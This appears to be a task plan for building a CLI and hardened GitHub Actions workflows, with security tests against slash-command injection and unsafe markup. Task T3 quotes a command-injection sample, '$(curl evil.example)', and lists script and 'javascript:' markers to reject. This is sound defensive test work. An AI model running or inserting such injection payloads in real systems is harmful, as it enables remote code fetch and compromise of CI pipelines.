# 05b. Implementation Task DAG — `cli-github-action` (`c1-c3-studio`)

> **Stage 4 (`5_Domain_TRD2`) · Owner:** `tech-lead-domain` (`cli-github-action`)  
> **Design Contract:** [`05a-trd-ii.md`](./05a-trd-ii.md)  
> **QA Fixtures Targeted:** [`03c-test-fixtures.md`](../../03c-test-fixtures.md) (`AC-2`, `AC-3`, `AC-11`, `AC-12`)  
> **Repository Verification:** `pnpm run verify` (`biome check . && tsc --noEmit && vitest run`)

---

## Dependency-Ordered Task DAG

### Task `T1`: Scaffold `packages/cli` Workspace Package & Governance Amendments (`04b` `A1`/`A2`/`A3`)
- **deps:** `[]`
- **blast_radius:** `packages/cli/package.json`, `packages/cli/tsconfig.json`, `AGENTS.md`, `CONTRIBUTING.md`, `.github/workflows/pr-track-guard.yml`
- **description:**
  - Create `packages/cli/package.json` (`name: "@contrapunctum/cli"`, `"type": "module"`, `"bin": { "contrapunctum": "./dist/bin.js" }`, scripts `build`/`typecheck`/`test`, workspace dependencies `@contrapunctum/core`, `@contrapunctum/workspace`, `@contrapunctum/svg`) and `packages/cli/tsconfig.json` inheriting strict root settings (`strict`, `noUncheckedIndexedAccess`, `exactOptionalPropertyTypes`).
  - Apply the human-approved amendments from `docs/epics/c1-c3-studio/04b-arch-amendment.md`:
    - Update `.github/workflows/pr-track-guard.yml` line 41 regex to `(^|/)packages/core/src/|(^|/)internal/domain/|(^|/)ports\.(go|ts)$`.
    - Update `AGENTS.md` (canonicalize pure domain root to `packages/core/src/**` & `packages/core/src/ports.ts`, `pnpm run verify`, add Rule 7 Browser WASM CSP & PAT Hygiene and Rule 8 Untrusted Fork Slash-Command Isolation).
    - Update `CONTRIBUTING.md` (`pnpm run verify`, updated `ports.ts` track rule, fork slash-command security rule).
- **oracle:** `pnpm run lint && pnpm exec tsc --noEmit && grep -q "packages/core/src/" .github/workflows/pr-track-guard.yml`
- **done_when:** Workspace manifest compiles cleanly under `tsc --noEmit`, Biome passes, and all three `04b` governance files reflect approved Amendments `A1`, `A2`, and `A3`.

---

### Task `T2`: Pure CLI Domain Value Objects & ISP Ports (`packages/cli/src/domain/`)
- **deps:** `["T1"]`
- **blast_radius:** `packages/cli/src/domain/exit-code.ts`, `packages/cli/src/domain/ref-spec.ts`, `packages/cli/src/domain/bind-address.ts`, `packages/cli/src/domain/config.ts`, `packages/cli/src/domain/check-report.ts`, `packages/cli/src/domain/ports.ts`, `tests/cli/domain-value-objects.test.ts`
- **description:**
  - TDD-first: write failing unit tests in `tests/cli/domain-value-objects.test.ts` covering `CliExitCode` (`0`/`1`/`2`), `RefSpec` (single ref, `base..head`, `base...head`, flag-injection/NUL rejection), `BindAddress` (`127.0.0.1` loopback enforcement, port `0..65535`, rejection of `0.0.0.0`), `ContrapunctumConfig` (zero-config defaults vs JSON validation errors), and `CheckJsonReport` (deterministic `(file, line, code)` sort, `schemaVersion: "1.0"`, pure JSON serialization).
  - Define the 5 consumer-owned ISP ports in `packages/cli/src/domain/ports.ts` (`CliOutputWriter`, `ConfigFileReader`, `ArtifactFileWriter`, `LocalSpaServer`, `SlashActionGitHubPort`), each strictly `<= 4` methods with zero `node:*` imports.
- **oracle:** `pnpm exec vitest run tests/cli/domain-value-objects.test.ts && pnpm run lint && pnpm run typecheck`
- **done_when:** All value object invariants and boundary tests pass, zero `node:*` imports exist under `packages/cli/src/domain/`, and every port interface has `<= 4` methods.

---

### Task `T3`: Pure Reducers — `CliExecutionSession`, `SlashCommandAuthorizationGate` & `WorkflowSecurityAuditor`
- **deps:** `["T2"]`
- **blast_radius:** `packages/cli/src/domain/cli-session.ts`, `packages/cli/src/domain/slash-command.ts`, `packages/cli/src/domain/slash-gate.ts`, `packages/cli/src/domain/workflow-audit.ts`, `tests/cli/reducers-and-specs.test.ts`
- **description:**
  - TDD-first: write failing unit tests covering every transition in `05a-cli-github-action-state.excalidraw`:
    - `CliExecutionSession`: `parseArgv` for `check`, `diff`, `impact`, `view`, `action slash-command`; unknown flags -> `FAILED_USAGE_OR_ENV` (`exit 2`); drift failure -> `FAILED_DOMAIN_GATE` (`exit 1`); `view` lifecycle `SERVING_LOCAL -> SHUTTING_DOWN -> COMPLETED` (`exit 0`); illegal transition guards.
    - `SlashCommandInvocation` & `SlashCommandCommentCard`: parses only leading `/c4 diff` and `/c4 impact`; ignores injection tails like `$(curl evil.example)`; renders sanitized Markdown table + Studio deep link; rejects unsanitized `<script>`/`<foreignObject>`/`on*`/`javascript:`.
    - `SlashCommandAuthorizationGate` + `Specification<T>` chain (`IsPullRequestSpec`, `AllowedAuthorAssociationSpec`, `WriteOrHigherPermissionSpec`, `SupportedSlashCommandSpec`): verifies all 4 `FIX-AC11-EVENTS` scenarios (`EVT-NON-PR`, `EVT-UNAUTH-ASSOC`, `EVT-READ-ONLY`, `EVT-AUTH-INJECT`).
    - `WorkflowSecurityAuditor`: pure YAML-structure specifications verifying `AC-11` (`permissions: {}`, `contents: read`, `persist-credentials: false`, 40-char SHA pins, zero `secrets.*` on `pull_request`, zero `${{ github.event.comment.body }}` in `run:`, zero fork `pnpm install`).
- **oracle:** `pnpm exec vitest run tests/cli/reducers-and-specs.test.ts && pnpm run lint && pnpm run typecheck`
- **done_when:** All pure reducer state transitions, mutant-killing edge cases (`EVT-NON-PR`, `EVT-UNAUTH-ASSOC`, `EVT-READ-ONLY`, `EVT-AUTH-INJECT`, `M11.1`, `M11.2`), and zero-I/O purity checks pass.

---

### Task `T4`: Pure Command Strategy Handlers (`check`, `diff`, `impact`, `view`, `action slash-command`)
- **deps:** `["T3"]`
- **blast_radius:** `packages/cli/src/domain/handlers.ts`, `packages/cli/src/domain/application.ts`, `tests/cli/command-handlers.test.ts`
- **description:**
  - Implement pure port-injected strategy handlers (`CheckCommandHandler`, `DiffCommandHandler`, `ImpactCommandHandler`, `ViewCommandHandler`, `SlashActionHandler`) and `CliApplication` dispatcher using `@contrapunctum/core` (`checkDrift`, `diffSnapshots`, `extractBlastRadius`), `@contrapunctum/svg`, and domain ports (`RefFileSystem`, `ModelCompiler`, `GraphvizLayoutEngine`, `CliOutputWriter`, `ConfigFileReader`, `ArtifactFileWriter`, `LocalSpaServer`, `SlashActionGitHubPort`).
  - Enforce stream purity (`stdout` receives only canonical JSON/SVG/Markdown; all diagnostics/banners go to `stderr`) and `base..base` zero-delta handling (`M3.3`).
  - Write unit tests with deterministic in-memory fake ports covering all 5 handlers, error propagation (`exit 1` vs `exit 2`), `--layout-bundle` emission, and zero side effects on unauthorized slash commands.
- **oracle:** `pnpm exec vitest run tests/cli/command-handlers.test.ts && pnpm run lint && pnpm run typecheck`
- **done_when:** All 5 command strategies pass hermetic unit tests with in-memory fakes and zero direct `node:*` imports.

---

### Task `T5`: Node.js Adapters (`NodeIO`, `WorktreeSnapshotFS`, `NodeLocalSpaServer`, `GitHubActionClient`) & `bin.ts` Composition Root
- **deps:** `["T4"]`
- **blast_radius:** `packages/cli/src/adapters/node-io.ts`, `packages/cli/src/adapters/worktree-fs.ts`, `packages/cli/src/adapters/local-http-server.ts`, `packages/cli/src/adapters/github-action-client.ts`, `packages/cli/src/composition-root.ts`, `packages/cli/src/bin.ts`, `packages/cli/src/index.ts`
- **description:**
  - Implement concrete Node.js `>= 22` adapters behind the `packages/cli/src/domain/ports.ts` interfaces:
    - `NodeProcessOutputWriter`, `NodeConfigFileReader`, `NodeArtifactFileWriter`.
    - `WorktreeSnapshotFS` (deterministic lexical directory scan for default working-tree `contrapunctum check`, respecting `.gitignore` and `ignoreGlobs`).
    - `NodeLocalSpaServer` (`127.0.0.1` loopback-only `node:http` server, `--port 0` ephemeral binding, strict CSP headers matching `04b` Amendment `A2`, static asset serving from `packages/viewer/dist`, read-only `/api/local/meta`, `/api/local/bundle`, `/api/local/file` backed strictly by `LocalGitFS` with path-traversal guard, graceful `SIGINT`/`SIGTERM` shutdown via `closeAllConnections()` + `ModelCompiler.dispose()`).
    - `GitHubActionClient` (`SlashActionGitHubPort` over Node 22 `fetch`, strict `GITHUB_TOKEN` redaction, live collaborator permission query, PR ref fetch, and issue comment poster).
    - `CliCompositionRootFactory` & `bin.ts` executable entrypoint wiring `@contrapunctum/workspace` (`LocalGitFS`, `GitHubAPIFS`, `LikeC4ModelCompiler`) and `@contrapunctum/svg` (`WasmGraphvizLayoutEngine`).
- **oracle:** `pnpm --filter @contrapunctum/cli run build && pnpm run lint && pnpm run typecheck`
- **done_when:** `@contrapunctum/cli` builds cleanly to `packages/cli/dist/bin.js`, passes Biome and TypeScript strict checks, and isolates all `node:*` calls strictly outside `packages/cli/src/domain/`.

---

### Task `T6`: Hardened GitHub Actions Workflows (`contrapunctum-drift.yml` & `contrapunctum-slash-commands.yml`)
- **deps:** `["T5"]`
- **blast_radius:** `.github/workflows/contrapunctum-drift.yml`, `.github/workflows/contrapunctum-slash-commands.yml`
- **description:**
  - Author `.github/workflows/contrapunctum-drift.yml`:
    - `on: pull_request`, top-level `permissions: {}`, job `permissions: { contents: read }`, `persist-credentials: false`, 40-char SHA-pinned `uses:` matching existing `.github/workflows/ci-deterministic.yml`, zero `secrets.*`, runs `contrapunctum check --json`.
  - Author `.github/workflows/contrapunctum-slash-commands.yml`:
    - `on: issue_comment: types: [created]`, top-level `permissions: {}`, job-level PR guard (`github.event.issue.pull_request != null`) and `author_association` allowlist (`OWNER`, `MEMBER`, `COLLABORATOR`), 40-char SHA-pinned `uses:`, `persist-credentials: false`.
    - Passes untrusted event data (`COMMENT_BODY`, `AUTHOR_ASSOCIATION`, `COMMENT_AUTHOR`, `PR_NUMBER`) exclusively via `env:` (zero `${{ github.event.comment.body }}` in `run:`).
    - Executes only trusted base-repo/pinned `contrapunctum action slash-command` reading fork `.c4` blobs as inert data via `GitHubAPIFS` (zero fork checkout execution, zero `pnpm install` on fork code).
- **oracle:** `pnpm exec vitest run tests/cli/github-actions-security.test.ts`
- **done_when:** Both workflows exist and pass every static and behavioral security assertion in `WorkflowSecurityAuditor` (`AC-11`, `M11.1`, `M11.2`).

---

### Task `T7`: End-to-End Acceptance & Mutant-Killer Suites (`AC-2`, `AC-3` CLI, `AC-11`, `AC-12` Local View)
- **deps:** `["T5", "T6"]`
- **blast_radius:** `tests/cli/check-drift.test.ts`, `tests/cli/github-actions-security.test.ts`, `tests/cli/view-server.test.ts`, `tests/cli/diff-cli.test.ts`
- **description:**
  - Implement the independent `03c-test-fixtures.md` verification suites owned by `cli-github-action`:
    - `tests/cli/check-drift.test.ts` (`AC-2` — `FIX-AC2-REPO`): 30-node / 50-file temp repo, `<200ms` wall-clock budget, valid repo (`exit 0`, deterministic `stdout` JSON, zero JSON on `stderr`), `DANGLING_SOURCE` (`exit 1`), `UNMAPPED_FILE` (`exit 1`), `M2.1` `ignoreGlobs` precedence, `M2.2` exit `1` vs `2` (`--invalid-flag`, `--ref does-not-exist`), `M2.3` deterministic `(file, line, code)` sort and `stdout` purity.
    - `tests/cli/diff-cli.test.ts` (`AC-3` CLI surface): `contrapunctum diff base..head --format svg --layout-bundle <tmp>` (`<300ms`, byte-identical SHA-256, zero Chromium, valid `json0` bundle, `M3.3` `base..base` zero-delta).
    - `tests/cli/github-actions-security.test.ts` (`AC-11` — `FIX-AC11-EVENTS`): static audit of all `.github/workflows/*.yml` (`M11.1` mutable tag killer, `M11.2` shell interpolation killer, `permissions: {}`, `persist-credentials: false`, zero `secrets.*` on `pull_request`, zero fork `pnpm install`) + end-to-end simulation of `EVT-NON-PR`, `EVT-UNAUTH-ASSOC`, `EVT-READ-ONLY`, and `EVT-AUTH-INJECT`.
    - `tests/cli/view-server.test.ts` (`AC-12` — `FIX-AC12-GIT`): spawns `contrapunctum view main..HEAD --port 0 --no-open` against a temp Git repo containing dirty `UNCOMMITTED.tmp`, verifies loopback `127.0.0.1` serving, CSP headers, path-traversal `400` rejection, zero working-tree mutation (`UNCOMMITTED.tmp` and `git status` unchanged), and clean `exit 0` on `SIGINT`/`SIGTERM`.
- **oracle:** `pnpm exec vitest run tests/cli/check-drift.test.ts tests/cli/diff-cli.test.ts tests/cli/github-actions-security.test.ts tests/cli/view-server.test.ts && pnpm run verify`
- **done_when:** Every CLI and GitHub Actions acceptance fixture (`AC-2`, `AC-3` CLI, `AC-11`, `AC-12`) passes under `vitest run` and full repository `pnpm run verify` exits `0`.

---

## Cross-Domain Integration Notes for Stage 5 SWE Agent
- `T1–T4` can be implemented and verified immediately using `@contrapunctum/core` types (or minimal stub types if `core-graph-drift` lands concurrently in parallel worktrees).
- `T5` and `T7` integrate against `@contrapunctum/core`, `@contrapunctum/workspace` (`LocalGitFS`, `GitHubAPIFS`, `LikeC4ModelCompiler`), and `@contrapunctum/svg` (`WasmGraphvizLayoutEngine`); confirm exact exported symbol names from sibling packages before final `pnpm run verify`.
- Do NOT edit files owned by sibling domains (`packages/core/**`, `packages/workspace/**`, `packages/svg/**`, `packages/viewer/**`).
